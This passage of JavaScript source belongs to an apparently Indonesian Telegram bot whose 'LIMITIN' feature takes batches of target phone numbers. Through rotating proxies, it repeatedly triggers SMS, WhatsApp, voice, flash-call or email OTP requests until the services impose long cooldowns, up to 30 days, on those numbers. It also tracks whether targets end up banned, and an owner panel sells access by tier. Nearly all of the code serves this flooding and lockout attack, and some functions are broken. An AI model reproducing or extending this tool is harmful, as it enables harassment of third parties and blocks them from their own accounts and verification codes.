    const durasiLabel = Number(state.durasi) >= 9999
        ? 'MAX'
        : `${state.durasi || 0} JAM`;

    return `
<h2>📱 KIRIM NOMOR TARGET</h2>

<table bordered striped>
    <tr>
        <th>INFORMASI SESI</th>
        <th>DETAIL</th>
    </tr>
    <tr>
        <td>🌐 Mode</td>
        <td><b>${esc(String(state.mode || '-').toUpperCase())}</b></td>
    </tr>
    <tr>
        <td>📡 Metode</td>
        <td><b>${esc(String(state.metode || '-').toUpperCase())}</b></td>
    </tr>
    <tr>
        <td>⏱️ Durasi</td>
        <td><b>${esc(durasiLabel)}</b></td>
    </tr>
    <tr>
        <td>📊 Status</td>
        <td>🟢 MENUNGGU NOMOR</td>
    </tr>
    <tr>
        <td>📦 Maksimal</td>
        <td><b>${LIMITIN_CFG.MAX_BATCH} NOMOR</b></td>
    </tr>
</table>

<h3>📋 INSTRUKSI</h3>
<blockquote>
Silakan kirim nomor target.

• Bisa mengirim satu nomor.
• Bisa mengirim banyak nomor sekaligus.
• Pisahkan nomor menggunakan newline atau koma.
</blockquote>
`;
};

    
const limitinBlokInputNomor = (state, durasiLabel) => { `
    <h2>📱 KIRIM NOMOR TARGET</h2>
    <hr/>

    <h3>📊 INFORMASI SESI</h3>
    <table bordered striped>
        <tr>
            <th>Informasi</th>
            <th>Detail</th>
        </tr>
        <tr>
            <td>🌐 Mode</td>
            <td><b>${esc(state.mode.toUpperCase())}</b></td>
        </tr>
        <tr>
            <td>📡 Metode</td>
            <td><b>${esc(state.metode.toUpperCase())}</b></td>
        </tr>
        <tr>
            <td>⏱ Durasi</td>
            <td><b>${esc(durasiLabel)}</b></td>
        </tr>
        <tr>
            <td>📌 Status</td>
            <td>🟡 MENUNGGU NOMOR</td>
        </tr>
        <tr>
            <td>📦 Maksimal</td>
            <td><b>${LIMITIN_CFG.MAX_BATCH} nomor</b></td>
        </tr>
    </table>

    <h3>📝 PETUNJUK PENGIRIMAN</h3>
    <blockquote>
        Kirim satu atau beberapa nomor target.

        Pisahkan nomor menggunakan:
        <pre>Baris baru
Koma (,)</pre>
    </blockquote>

    <hr/>
    <p><i>Silakan kirim nomor target melalui chat ini.</i></p>
`;
};

const limitinBlokKonfirmasi = (state) => {
    const durasiLabel = state.durasi >= 9999 ? 'MAX' : state.durasi + ' jam';
    const daftar = state.nomorList.map((n) => '+' + n).join('\n');
    return `
        <h2>✅ KONFIRMASI SESI</h2>
        <hr/>

        <h3>📊 RINGKASAN SESI</h3>
        <table bordered striped>
            <tr>
                <th>Informasi</th>
                <th>Detail</th>
            </tr>
            <tr>
                <td>Mode</td>
                <td><b>${esc(state.mode.toUpperCase())}</b></td>
            </tr>
            <tr>
                <td>Metode</td>
                <td><b>${esc(state.metode.toUpperCase())}</b></td>
            </tr>
            <tr>
                <td>Durasi</td>
                <td><b>${esc(durasiLabel)}</b></td>
            </tr>
            <tr>
                <td>Total Target</td>
                <td><b>${state.nomorList.length}</b> nomor</td>
            </tr>
        </table>

        <h3>📋 DAFTAR NOMOR TARGET</h3>
        <blockquote>
            <pre>${esc(daftar)}</pre>
        </blockquote>

        <hr/>
        <h3>🟢 SIAP DIEKSEKUSI</h3>
        <p>Periksa kembali data sesi sebelum memulai.</p>
        <p>Tekan tombol <b>MULAI</b> untuk melanjutkan.</p>
    `;
};


const limitinTeksProgress = (state, nomor, nomorIdx, attempt, cooldownMax, reason) => {
    const targetDetik = state.durasi >= 9999
        ? 30 * 24 * 3600
        : Math.round(state.durasi * 3600);

    const bar = limitinBar(cooldownMax, targetDetik);

    const persen = targetDetik > 0
        ? Math.min(Math.round((cooldownMax / targetDetik) * 100), 100)
        : 0;

    const progressNomor = Math.min(
        state.nomorList.length,
        nomorIdx + 1
    );

    const modeMax = state.durasi >= 9999;

    let isi = `
        <h2>⚡ LIMITIN BERJALAN</h2>
        <p>🟢 <b>Status: RUNNING</b></p>
        <hr/>

        <h3>📊 INFORMASI SESI</h3>
        <table bordered striped>
            <tr>
                <th>Informasi</th>
                <th>Detail</th>
            </tr>
            <tr>
                <td>🌐 Mode</td>
                <td><b>${esc(state.mode.toUpperCase())}</b></td>
            </tr>
            <tr>
                <td>📡 Metode</td>
                <td><b>${esc(state.metode.toUpperCase())}</b></td>
            </tr>
            <tr>
                <td>📱 Nomor</td>
                <td><code>+${esc(nomor)}</code></td>
            </tr>
        </table>

        <h3>⚙️ DETAIL PROSES</h3>
        <table bordered striped>
            <tr>
                <th>Informasi</th>
                <th>Detail</th>
            </tr>
            <tr>
                <td>Progress Nomor</td>
                <td><b>${progressNomor}/${state.nomorList.length}</b></td>
            </tr>
            <tr>
                <td>Attempt</td>
                <td><b>${attempt}/${MAKS_ATTEMPT_LIMITIN}</b></td>
            </tr>
            <tr>
                <td>Cooldown</td>
                <td>${limitinFormatDurasi(cooldownMax)}</td>
            </tr>
            <tr>
                <td>Target</td>
                <td>${limitinFormatDurasi(targetDetik)}</td>
            </tr>
            <tr>
                <td>Reason</td>
                <td><code>${esc(reason)}</code></td>
            </tr>
        </table>

        <h3>📈 PROGRESS LIMITIN</h3>
        <blockquote>
            <h3>${bar}</h3>
            <h2>${persen}%</h2>
            <p>Persentase sisa cooldown</p>
        </blockquote>

        <h3>🔄 STATUS ATTEMPT</h3>
        <blockquote>
            <b>${attempt}</b> / ${MAKS_ATTEMPT_LIMITIN}
            <p>Attempt berjalan</p>
        </blockquote>
    `;

    if (modeMax) {
        isi += `
            <hr/>
            <h3>♾️ MODE MAX AKTIF</h3>
            <p><i>Mode durasi maksimum aktif.</i></p>
        `;
    }

    isi += `
        <hr/>
        <p>
            ⚡ <b>LIMITIN ENGINE</b><br/>
            <i>Monitoring proses berlangsung...</i>
        </p>
    `;

    return isi;
};

const limitinTeksHasil = (state, hasilPerNomor) => {
    const ikonStatus = {
        sukses: '✅',
        banned: '⛔',
        cancel: '❌',
        error: '⚠️',
        max_attempt: '⌛'
    };

    const hitung = (status) =>
        hasilPerNomor.filter(h => h.status === status).length;

    const total = hasilPerNomor.length;
    const sukses = hitung('sukses');
    const banned = hitung('banned');
    const cancel = hitung('cancel');
    const error = hitung('error');
    const maxAttempt = hitung('max_attempt');

    let isi = `
<h2>✅ LIMITIN SELESAI</h2>

<h3>📊 RINGKASAN SESI</h3>
<table bordered striped>
    <tr>
        <th>INFORMASI</th>
        <th>DETAIL</th>
    </tr>
    <tr>
        <td>Mode</td>
        <td><b>${esc(state.mode.toUpperCase())}</b></td>
    </tr>
    <tr>
        <td>Metode</td>
        <td><b>${esc(state.metode.toUpperCase())}</b></td>
    </tr>
    <tr>
        <td>Total Nomor</td>
        <td><b>${total}</b></td>
    </tr>
    <tr>
        <td>Berhasil</td>
        <td>✅ ${sukses}</td>
    </tr>
    <tr>
        <td>Banned</td>
        <td>⛔ ${banned}</td>
    </tr>
    <tr>
        <td>Dibatalkan</td>
        <td>❌ ${cancel}</td>
    </tr>
    <tr>
        <td>Error</td>
        <td>⚠️ ${error}</td>
    </tr>
    <tr>
        <td>Max Attempt</td>
        <td>⌛ ${maxAttempt}</td>
    </tr>
</table>

<h3>📋 DETAIL HASIL</h3>
<table bordered striped>
    <tr>
        <th>NO</th>
        <th>NOMOR</th>
        <th>STATUS</th>
        <th>ATTEMPT</th>
        <th>COOLDOWN</th>
    </tr>
`;

    hasilPerNomor.forEach((h, i) => {
        const ikon = ikonStatus[h.status] || '⌛';

        isi += `
    <tr>
        <td>${i + 1}</td>
        <td><code>+${esc(h.nomor)}</code></td>
        <td>${ikon} ${esc(String(h.status).toUpperCase())}</td>
        <td>${Number(h.attempt) || 0}x</td>
        <td>${limitinFormatDurasi(Number(h.cooldownMax) || 0)}</td>
    </tr>
`;
    });

    isi += `
</table>

<h3>✨ PROSES SELESAI</h3>
<blockquote>
Seluruh hasil sesi telah dirangkum.
</blockquote>
`;

    return isi;
};
const limitinKeyboardMode = () => Markup.inlineKeyboard([
    [Markup.button.callback('🌐 PROXY MODE', 'limitin_mode_proxy'), Markup.button.callback('🖥 SERVER MODE', 'limitin_mode_server')],
    [Markup.button.callback('❌ BATAL', 'close_inline')]
]);

const limitinKeyboardMetode = () => Markup.inlineKeyboard([
    [Markup.button.callback('📢 SMS', 'limitin_met_sms'), Markup.button.callback('📱 WA OLD', 'limitin_met_wa_old')],
    [Markup.button.callback('🎙 TELEPON', 'limitin_met_voice'), Markup.button.callback('⚡ FLASH', 'limitin_met_flash')],
    [Markup.button.callback('📝 EMAIL', 'limitin_met_email_otp')],
    [Markup.button.callback('⬅️ KEMBALI', 'menu_limitin')]
]);

const limitinKeyboardDurasi = (metode) => {
    if (!metode) {
        console.error('[LIMITIN] Metode tidak ditemukan:', metode);
        throw new Error('Metode LIMITIN belum ditentukan');
    }

    return Markup.inlineKeyboard([
        [
            Markup.button.callback('🕒 1J', `limitin_dur_1_${metode}`),
            Markup.button.callback('🕒 7J', `limitin_dur_7_${metode}`),
            Markup.button.callback('🕒 12J', `limitin_dur_12_${metode}`)
        ],
        [
            Markup.button.callback('📅 24J', `limitin_dur_24_${metode}`),
            Markup.button.callback('📅 48J', `limitin_dur_48_${metode}`),
            Markup.button.callback('📅 72J', `limitin_dur_72_${metode}`)
        ],
        [Markup.button.callback('♾ MAX', `limitin_dur_max_${metode}`)],
        [Markup.button.callback('✏️ CUSTOM DURASI', `limitin_custom_${metode}`)],
        [Markup.button.callback('⬅️ KEMBALI', 'menu_limitin')]
    ]);
};


const limitinConvertHTML = (html) => {
    let hasil = String(html);

    // Bersihkan whitespace di dalam elemen
    hasil = hasil
        .replace(/(<(?:table|tr|th|td|p|h[1-6])[^>]*>)\s*/gi, '$1')
        .replace(/\s*(<\/(?:table|tr|th|td|p|h[1-6])>)/gi, '$1');

    // Pisahkan kolom tabel
    hasil = hasil
        .replace(/<\/th>\s*<th[^>]*>/gi, ' | ')
        .replace(/<\/td>\s*<td[^>]*>/gi, ' | ');

    // Pisahkan baris tabel
    hasil = hasil.replace(/<\/tr>\s*<tr[^>]*>/gi, '\n');

    // Heading
    hasil = hasil
        .replace(/<h[1-6][^>]*>/gi, '<b>')
        .replace(/<\/h[1-6]>/gi, '</b>\n');

    // Divider
    hasil = hasil.replace(/<hr\s*\/?>/gi, '\n━━━━━━━━━━━━━━━━━━\n');

    // Format tabel
    hasil = hasil
        .replace(/<table[^>]*>/gi, '\n')
        .replace(/<\/table>/gi, '\n')
        .replace(/<tr[^>]*>/gi, '')
        .replace(/<\/tr>/gi, '\n')
        .replace(/<th[^>]*>/gi, '<b>')
        .replace(/<\/th>/gi, '</b>')
        .replace(/<td[^>]*>/gi, '')
        .replace(/<\/td>/gi, '');

    // Paragraph
    hasil = hasil
        .replace(/<p[^>]*>/gi, '')
        .replace(/<\/p>/gi, '\n');

    // Line break
    hasil = hasil.replace(/<br\s*\/?>/gi, '\n');

    // Hapus whitespace berlebihan
    hasil = hasil
        .replace(/>\s+</g, '><')
        .replace(/[ \t]+\n/g, '\n')
        .replace(/\n[ \t]+/g, '\n')
        .replace(/\n{2,}/g, '\n\n')
        .trim();

    return hasil;
};


const limitinSafeEdit = async (ctx, teks, keyboard) => {
    const extra = keyboard || {};

    try {
        // EDIT PESAN MENJADI RICH MESSAGE
        if (ctx.callbackQuery?.message) {
            const chatId = ctx.callbackQuery.message.chat.id;
            const messageId = ctx.callbackQuery.message.message_id;

            await ctx.telegram.callApi('editMessageText', {
                chat_id: chatId,
                message_id: messageId,
                rich_message: {
                    html: String(teks)
                },
                ...extra
            });

            return;
        }
    } catch (e) {
        console.error('[LIMITIN RICH EDIT ERROR]', e.message);
    }

    try {
        // KIRIM RICH MESSAGE BARU
        const chatId =
            ctx.chat?.id ||
            ctx.callbackQuery?.message?.chat?.id;

        if (!chatId) {
            throw new Error('Chat ID tidak ditemukan');
        }

        await ctx.telegram.callApi('sendRichMessage', {
            chat_id: chatId,
            rich_message: {
                html: String(teks)
            },
            ...extra
        });

    } catch (e) {
        console.error('[LIMITIN RICH SEND ERROR]', e.message);
    }
};


const limitinReasonTeks = (reason) => {
    if (reason === null || reason === undefined) return 'no_response';
    if (typeof reason === 'string') return reason || 'no_response';
    if (typeof reason === 'number') return String(reason);
    if (typeof reason === 'object') {
        if (typeof reason.reason === 'string') return reason.reason;
        if (typeof reason.message === 'string') return reason.message;
        try { return JSON.stringify(reason); } catch (e) { return 'unknown_reason'; }
    }
    return String(reason);
};

const loopLimitin = async (nomor, metode, durasiTargetJam, mode, opsi = {}) => {
    const onProgress = opsi.onProgress || (() => {});
    const shouldCancel = opsi.shouldCancel || (() => false);
    const targetDetik = durasiTargetJam >= 9999 ? 30 * 24 * 3600 : Math.round(durasiTargetJam * 3600);
    let attempt = 0, cdMax = 0, reason = '-', status = 'stop', bannedViolation = null;
    while (attempt < MAKS_ATTEMPT_LIMITIN) {
        if (shouldCancel()) { status = 'cancel'; break; }
        attempt++;
        let proxyUrl = null;
        if (mode === 'proxy') {
            proxyUrl = getRandomProxy();
            if (!proxyUrl) {
                reason = 'no_proxy';
                status = 'error';
                onProgress(attempt, cdMax, reason);
                break;
            }
        }
        let respon = null;
        try { respon = await cek(nomor, metode, { proxy: proxyUrl, timeout: 15000 }); } catch (_) {}
        const cdNow = limitinCooldown(respon || {}, metode);
        if (cdNow > cdMax) cdMax = cdNow;
        reason = limitinReasonTeks(respon ? respon.reason : null);
        if (respon && respon.status === 'error') reason = limitinReasonTeks(respon.reason) + (respon.detail ? ' | ' + limitinReasonTeks(respon.detail) : '');
        if (respon && respon.reason === 'blocked' && (respon.violation_type || respon.appeal_token)) {
            bannedViolation = respon.violation_type || 'unknown';
            status = 'banned';
            onProgress(attempt, cdMax, reason);
            break;
        }
        onProgress(attempt, cdMax, reason);
        if (cdMax >= targetDetik) { status = 'sukses'; break; }
        const jedaDetik = cdNow > 0 ? Math.min(cdNow + 5, 300) : 30;
const akhirTunggu = Date.now() + jedaDetik * 1000;

while (Date.now() < akhirTunggu) {
    if (shouldCancel()) {
        status = 'cancel';
        break;
    }

    const sisaDetik = Math.max(
        0,
        Math.ceil((akhirTunggu - Date.now()) / 1000)
    );

    onProgress(attempt, Math.max(cdMax, sisaDetik), reason);

    await jeda(Math.min(1000, Math.max(1, akhirTunggu - Date.now())));
}

if (status === 'cancel') break;
    }
    if (attempt >= MAKS_ATTEMPT_LIMITIN && status === 'stop') status = 'max_attempt';
    return { status, attempt, cooldownMax: cdMax, targetDetik, reason, bannedViolation };
};

bot.command('limitin', async (ctx) => {
    const uid = String(ctx.from.id);
    LIMITIN_STATE.delete(uid);

    await limitinSafeEdit(
        ctx,
        limitinBlokMode(),
        limitinKeyboardMode()
    );
});

bot.action('menu_limitin', async (ctx) => {
    const uid = String(ctx.from.id);
    LIMITIN_STATE.delete(uid);
    await limitinSafeEdit(ctx, limitinBlokMode(), limitinKeyboardMode());
    await safeAnswer(ctx);
});

bot.action('limitin_mode_proxy', async (ctx) => {
    const uid = String(ctx.from.id);
    const proxies = (getDB().config && getDB().config.proxies) || [];
    if (proxies.length === 0) {
        await safeAnswer(ctx, 'Tidak ada proxy aktif. Gunakan SERVER MODE.', { show_alert: true });
        return;
    }
    LIMITIN_STATE.set(uid, { status: 'PICK_METHOD', mode: 'proxy' });
    await limitinSafeEdit(ctx,
        '🛡 <b>PROXY MODE</b>\n\n<blockquote>' +
        `Total: <b>Unlimited</b> proxy aktif\n` +
        'Rotasi: otomatis per-request\n\n' +
        'Siap lanjut ke pemilihan metode.</blockquote>',
        Markup.inlineKeyboard([
            [Markup.button.callback('➡️ LANJUT KE METODE', 'limitin_go_metode')],
            [Markup.button.callback('⬅️ KEMBALI', 'menu_limitin')]
        ]));
    await safeAnswer(ctx);
});

bot.action('limitin_mode_server', async (ctx) => {
    const uid = String(ctx.from.id);
    LIMITIN_STATE.set(uid, { status: 'PICK_METHOD', mode: 'server' });
    await limitinSafeEdit(ctx, limitinBlokMetode('server'), limitinKeyboardMetode());
    await safeAnswer(ctx);
});

bot.action('limitin_go_metode', async (ctx) => {
    const uid = String(ctx.from.id);
    const st = LIMITIN_STATE.get(uid);
    if (!st || st.status !== 'PICK_METHOD') return;
    await limitinSafeEdit(ctx, limitinBlokMetode(st.mode), limitinKeyboardMetode());
    await safeAnswer(ctx);
});

bot.action(/^limitin_met_(sms|wa_old|voice|flash|email_otp)$/, async (ctx) => {
    const metode = ctx.match[1];
    const uid = String(ctx.from.id);
    const st = LIMITIN_STATE.get(uid);
    if (!st || st.status !== 'PICK_METHOD') return;
    st.metode = metode;
    st.status = 'PICK_DURATION';
    LIMITIN_STATE.set(uid, st);
    await limitinSafeEdit(ctx, limitinBlokDurasi(st.mode, metode), limitinKeyboardDurasi(metode));
    await safeAnswer(ctx);
});


bot.action(/^limitin_dur_(1|7|12|24|48|72|max)_(sms|wa_old|voice|flash|email_otp)$/, async (ctx) => {
    const dRaw = ctx.match[1];
    const metode = ctx.match[2];

    const durasi = dRaw === 'max'
        ? 9999
        : LIMITIN_DURASI_PRESET[dRaw];

    const uid = String(ctx.from.id);
    const st = LIMITIN_STATE.get(uid);

    if (!st || st.status !== 'PICK_DURATION') {
        return safeAnswer(ctx);
    }

    if (!durasi) {
        return safeAnswer(ctx, 'Durasi tidak valid.');
    }

    // SIMPAN METODE DAN DURASI
    st.metode = metode;
    st.durasi = durasi;
    st.status = 'WAIT_NUMBER';

    LIMITIN_STATE.set(uid, st);

    await limitinSafeEdit(
        ctx,
        limitinBlokNomor(st),
        Markup.inlineKeyboard([
            [
                Markup.button.callback(
                    '❌ BATALKAN',
                    'menu_limitin'
                )
            ]
        ])
    );

    await safeAnswer(ctx);
});


bot.action(/^limitin_custom_(sms|wa_old|voice|flash|email_otp)$/, async (ctx) => {
    const metode = ctx.match[1];
    const uid = String(ctx.from.id);
    const st = LIMITIN_STATE.get(uid);
    if (!st || st.status !== 'PICK_DURATION') return;
    st.metode = metode;
    st.status = 'WAIT_CUSTOM_DUR';
    LIMITIN_STATE.set(uid, st);
    await limitinSafeEdit(ctx,
        '✏️ <b>CUSTOM DURASI</b>\n\n<blockquote>' +
        'Ketik durasi dalam jam.\n' +
        `Min ${LIMITIN_CFG.MIN_CUSTOM_HOURS} jam, maks ${LIMITIN_CFG.MAX_CUSTOM_HOURS} jam.\n` +
        'Contoh: 5 = 5 jam, atau 0.5 = 30 menit.</blockquote>',
        Markup.inlineKeyboard([[Markup.button.callback('❌ BATALKAN', 'menu_limitin')]]));
    await safeAnswer(ctx);
});

bot.hears(/^⚡\s*.+LIMITIN.*$/i, async (ctx) => {
    const uid = String(ctx.from.id);

    LIMITIN_STATE.delete(uid);

    await ctx.reply(
        limitinBlokMode(),
        {
            parse_mode: 'HTML',
            ...limitinKeyboardMode()
        }
    );
});
bot.action('limitin_start', async (ctx) => {
    const uid = String(ctx.from.id);
    const st = LIMITIN_STATE.get(uid);

    if (!st || st.status !== 'CONFIRM') {
        await safeAnswer(ctx, 'Sesi tidak valid atau sudah kedaluwarsa.', {
            show_alert: true
        });
        return;
    }

    const sCek = SESI_LIMITIN.get(uid);

    if (sCek && !sCek.cancelled && !sCek.finished) {
        await safeAnswer(ctx, 'Sesi lain masih berjalan.', {
            show_alert: true
        });
        return;
    }

    await safeAnswer(ctx);

    st.status = 'RUNNING';
    LIMITIN_STATE.set(uid, st);

    const sesi = {
        cancelled: false,
        finished: false,
        msgId: null,
        chatId: ctx.chat.id
    };

    SESI_LIMITIN.set(uid, sesi);

    let sent;

    try {
        sent = await ctx.telegram.callApi('sendMessage', {
    chat_id: ctx.chat.id,
    rich_message: {
        html:
            '⚡ <b>LIMITIN MEMULAI...</b>\n' +
            '<blockquote>' +
            `├─ Mode: <b>${esc(st.mode.toUpperCase())}</b>\n` +
            `├─ Metode: <b>${esc(st.metode.toUpperCase())}</b>\n` +
            `└─ Nomor: <b>${st.nomorList.length}</b>` +
            '</blockquote>'
    },
    reply_markup: Markup.inlineKeyboard([
        [Markup.button.callback('🛑 STOP', 'limitin_cancel')]
    ]).reply_markup
});

sesi.msgId = sent.message_id;

        sesi.msgId = sent.message_id;
    } catch (e) {
        SESI_LIMITIN.delete(uid);
        return;
    }

    (async () => {
        const hasilPerNomor = [];

        for (let idx = 0; idx < st.nomorList.length; idx++) {
            if (sesi.cancelled) {
                hasilPerNomor.push({
                    nomor: st.nomorList[idx],
                    status: 'cancel',
                    cooldownMax: 0,
                    attempt: 0,
                    reason: 'user_cancel'
                });
                break;
            }

            const nomor = st.nomorList[idx];

            // Antrean edit agar tidak terjadi edit Telegram bersamaan.
            let antreanEdit = Promise.resolve();

            const editProgress = (attempt, cooldownMax, reason) => {
                antreanEdit = antreanEdit.then(async () => {
                    if (sesi.cancelled || sesi.finished) return;

                    try {
                        await ctx.telegram.callApi('editMessageText', {
                            chat_id: sesi.chatId,
                            message_id: sesi.msgId,
                            rich_message: {
                                html: limitinTeksProgress(
                                    st,
                                    nomor,
                                    idx,
                                    attempt,
                                    cooldownMax,
                                    reason
                                )
                            },
                            reply_markup: Markup.inlineKeyboard([
                                [
                                    Markup.button.callback(
                                        '🛑 STOP',
                                        'limitin_cancel'
                                    )
                                ]
                            ]).reply_markup
                        });
                    } catch (err) {
                        if (!String(err.message).includes('message is not modified')) {
                            console.error('[LIMITIN UPDATE]', err.message);
                        }
                    }
                });

                return antreanEdit;
            };

            let hasil;

            try {
                hasil = await loopLimitin(
                    nomor,
                    st.metode,
                    st.durasi,
                    st.mode,
                    {
                        onProgress: editProgress,
                        shouldCancel: () => sesi.cancelled
                    }
                );
            } catch (e) {
                hasil = {
                    status: 'error',
                    attempt: 0,
                    cooldownMax: 0,
                    reason: e.message,
                    bannedViolation: null
                };
            }

            // Tunggu seluruh antrean edit selesai.
            await antreanEdit;

            hasilPerNomor.push({
                nomor: nomor,
                status: hasil.status,
                cooldownMax: hasil.cooldownMax,
                attempt: hasil.attempt,
                reason: hasil.reason,
                bannedViolation: hasil.bannedViolation
            });

            if (sesi.cancelled) break;
        }

        sesi.finished = true;

        try {
            await ctx.telegram.callApi('editMessageText', {
                chat_id: sesi.chatId,
                message_id: sesi.msgId,
                rich_message: {
                    html: limitinTeksHasil(st, hasilPerNomor)
                },
                reply_markup: Markup.inlineKeyboard([
                    [
                        Markup.button.callback(
                            '🔄 LIMITIN LAGI',
                            'menu_limitin'
                        )
                    ],
                    [
                        Markup.button.callback(
                            '🏠 MENU UTAMA',
                            'back_to_menu'
                        )
                    ]
                ]).reply_markup
            });
        } catch (e) {
            console.error('[LIMITIN HASIL ERROR]', e.message);
        }

        SESI_LIMITIN.delete(uid);
        LIMITIN_STATE.delete(uid);
    })().catch((e) => {
        console.error('[LIMITIN FATAL]', e);

        sesi.finished = true;
        SESI_LIMITIN.delete(uid);
        LIMITIN_STATE.delete(uid);
    });
});

bot.action('limitin_cancel', async (ctx) => {
    const uid = String(ctx.from.id);
    const sesi = SESI_LIMITIN.get(uid);
    if (sesi) sesi.cancelled = true;
    await safeAnswer(ctx, 'Menghentikan sesi...');
    await limitinSafeEdit(ctx,
        '🛑 <b>STOP REQUESTED</b>\n<blockquote>Sesi akan berhenti setelah iterasi saat ini selesai.</blockquote>');
});


bot.on('text', async (ctx, next) => {
    const uid = String(ctx.from.id);
    const st = LIMITIN_STATE.get(uid);

    if (!st) return next();

    const teks = ctx.message?.text || '';
    if (!teks) return next();

    const tombolBatal = Markup.inlineKeyboard([
        [Markup.button.callback('❌ BATALKAN', 'menu_limitin')]
    ]);

    if (st.status === 'WAIT_CUSTOM_DUR') {
        const val = parseFloat(String(teks).replace(',', '.').trim());

        if (
            !isFinite(val) ||
            val < LIMITIN_CFG.MIN_CUSTOM_HOURS ||
            val > LIMITIN_CFG.MAX_CUSTOM_HOURS
        ) {
            await limitinSafeEdit(
                ctx,
                '⚠️ <b>Durasi tidak valid.</b>\n' +
                `<blockquote>Min ${LIMITIN_CFG.MIN_CUSTOM_HOURS} jam, maks ${LIMITIN_CFG.MAX_CUSTOM_HOURS} jam.</blockquote>`,
                tombolBatal
            );
            return;
        }

        st.durasi = val < 1 ? val : Math.round(val);
        st.status = 'WAIT_NUMBER';

        LIMITIN_STATE.set(uid, st);

        await limitinSafeEdit(
            ctx,
            limitinBlokNomor(st),
            tombolBatal
        );
        return;
    }

    if (st.status === 'WAIT_NUMBER') {
        const numbers = limitinSaringNomor(teks);

        if (numbers.length === 0) {
            await limitinSafeEdit(
                ctx,
                '⚠️ <b>Nomor tidak valid.</b>\n' +
                '<blockquote>Kirim ulang dengan format internasional.</blockquote>'
            );
            return;
        }

        if (numbers.length > LIMITIN_CFG.MAX_BATCH) {
            await limitinSafeEdit(
                ctx,
                '⚠️ <b>Batch terlalu besar.</b>\n' +
                `<blockquote>Maks ${LIMITIN_CFG.MAX_BATCH} nomor per sesi.</blockquote>`
            );
            return;
        }

        st.nomorList = numbers;
        st.status = 'CONFIRM';

        LIMITIN_STATE.set(uid, st);

        await limitinSafeEdit(
            ctx,
            limitinBlokKonfirmasi(st),
            Markup.inlineKeyboard([
                [
                    Markup.button.callback(
                        '▶️ MULAI EKSEKUSI',
                        'limitin_start'
                    )
                ],
                [
                    Markup.button.callback(
                        '❌ BATALKAN',
                        'menu_limitin'
                    )
                ]
            ])
        );
        return;
    }

    return next();
});


bot.on('text', async (ctx, next) => {
    const userIdStr = ctx.from.id.toString();
    const dbUserCheck = getDB().users[userIdStr];
    if (!isOwner(ctx.from.id) && dbUserCheck && dbUserCheck.banned) return ctx.reply('🚫 Akses bot Anda sedang dibanned. Hubungi admin jika ini keliru.');
    const rawText = (ctx.message && ctx.message.text) ? ctx.message.text : '';
    if (!rawText) return next();

const pending = pendingJumlahDetek.get(userIdStr);

    if (pending && pending.chatId === ctx.chat.id) {
        const input = rawText.trim();

        if (input.toLowerCase() === 'batal') {
            pendingJumlahDetek.delete(userIdStr);
            return ctx.reply('❌ Pemilihan jumlah dibatalkan.');
        }

        const jumlah = Number(input);

        if (!Number.isInteger(jumlah) || jumlah < 1) {
            return ctx.reply('⚠️ Masukkan angka bulat lebih dari 0.');
        }

        const db = bacaProses();
        const antrean = db[userIdStr];

        if (!antrean || !antrean.numbers?.length) {
            pendingJumlahDetek.delete(userIdStr);
            return ctx.reply('❌ Antrean tidak ditemukan.');
        }

        pendingJumlahDetek.delete(userIdStr);

        return prosesPilihanJumlah(ctx, userIdStr, jumlah);
    }
    const owner = isOwner(ctx.from.id);

    if (owner && ownerState[ctx.from.id]) {
        const state = ownerState[ctx.from.id];
        const text = rawText.trim();

        if (text.toLowerCase() === 'batal' || text.toLowerCase() === '/cancel') {
            delete ownerState[ctx.from.id];
            delete tempProxyData[ctx.from.id];
            await ctx.reply(`✅ ${tb('Aksi dibatalkan.')}`, { parse_mode: 'HTML', ...Markup.inlineKeyboard([[Markup.button.callback(`🔙 ${tb('Kembali ke Panel')}`, "owner_back")]]) });
            return;
        }

        const temp = tempProxyData[ctx.from.id] || {};

        if (state === 'FREE_LIMIT_SET') {
            const limit=Number(text); const db=getDB();
            if (!Number.isInteger(limit) || limit<0 || limit>1000000) return ctx.reply('Limit tidak valid. Masukkan angka 0 sampai 1.000.000.');
            db.config.freeDailyLimit=limit; db.config.freeDailyLimitEnabled=limit!==0; saveDB(db); delete ownerState[ctx.from.id];
            return ctx.reply(limit===0 ? '✅ Limit harian FREE dinonaktifkan (unlimited).' : `✅ Limit harian FREE diatur menjadi ${limit} nomor per hari.`,{...Markup.inlineKeyboard([[Markup.button.callback('💎 Kembali','owner_tier_menu')]])});
        }
        if (state === 'TIER_UPGRADE') {
            const [idRaw,tierRaw,daysRaw]=text.split(',').map(x=>x.trim());
            const id=String(idRaw||''), tier=String(tierRaw||'').toUpperCase(), days=Number(daysRaw);
            const db=getDB();
            if (!/^\d{5,20}$/.test(id) || !db.config.tiers[tier] || tier==='FREE' || !Number.isInteger(days) || days<0) return ctx.reply('Format tidak valid atau tier tidak tersedia. Contoh: 123456789, VIP, 30');
            if (!db.users[id]) db.users[id]={id,name:'User',tier:'FREE',deteksi:0,today:0,joinedAt:new Date().toISOString()};
            db.users[id].tier=tier; db.users[id].expiredAt=days===0?null:new Date(Date.now()+days*86400000).toISOString(); db.users[id].banned=false;
            saveDB(db); delete ownerState[ctx.from.id];
            bot.telegram.sendMessage(id,`💎 Tier akun Anda diubah menjadi ${tier}. Masa aktif: ${days===0?'Permanen':days+' hari'}.`).catch(()=>{});
            return ctx.reply(`✅ User ${id} sekarang tier ${tier}. Expired: ${db.users[id].expiredAt||'Permanen'}`,{...Markup.inlineKeyboard([[Markup.button.callback('💎 Kembali','owner_tier_menu')]])});
        }
        if (state === 'USER_BAN') {
            const [idRaw,actionRaw]=text.split(',').map(x=>x.trim()); const id=String(idRaw||''); const action=String(actionRaw||'').toLowerCase();
            if (!/^\d{5,20}$/.test(id)||!['ban','unban'].includes(action)) return ctx.reply('Format: USER_ID, ban atau USER_ID, unban');
            if (isSuperOwner(id)) return ctx.reply('Owner utama tidak bisa dibanned.');
            const db=getDB(); if (!db.users[id]) db.users[id]={id,name:'User',tier:'FREE',deteksi:0,today:0,joinedAt:new Date().toISOString()};
            db.users[id].banned=action==='ban'; saveDB(db); delete ownerState[ctx.from.id];
            if(action==='ban') bot.telegram.sendMessage(id,'Akses bot Anda telah dinonaktifkan oleh admin.').catch(()=>{});
            return ctx.reply(`✅ User ${id}: ${action.toUpperCase()}.`,{...Markup.inlineKeyboard([[Markup.button.callback('💎 Kembali','owner_tier_menu')]])});
        }
        if (state === 'TIER_LIMITS') {
            const [tierRaw,maxRaw,delayRaw]=text.split(',').map(x=>x.trim()); const tier=String(tierRaw||'').toUpperCase(); const max=Number(maxRaw), delay=Number(delayRaw);
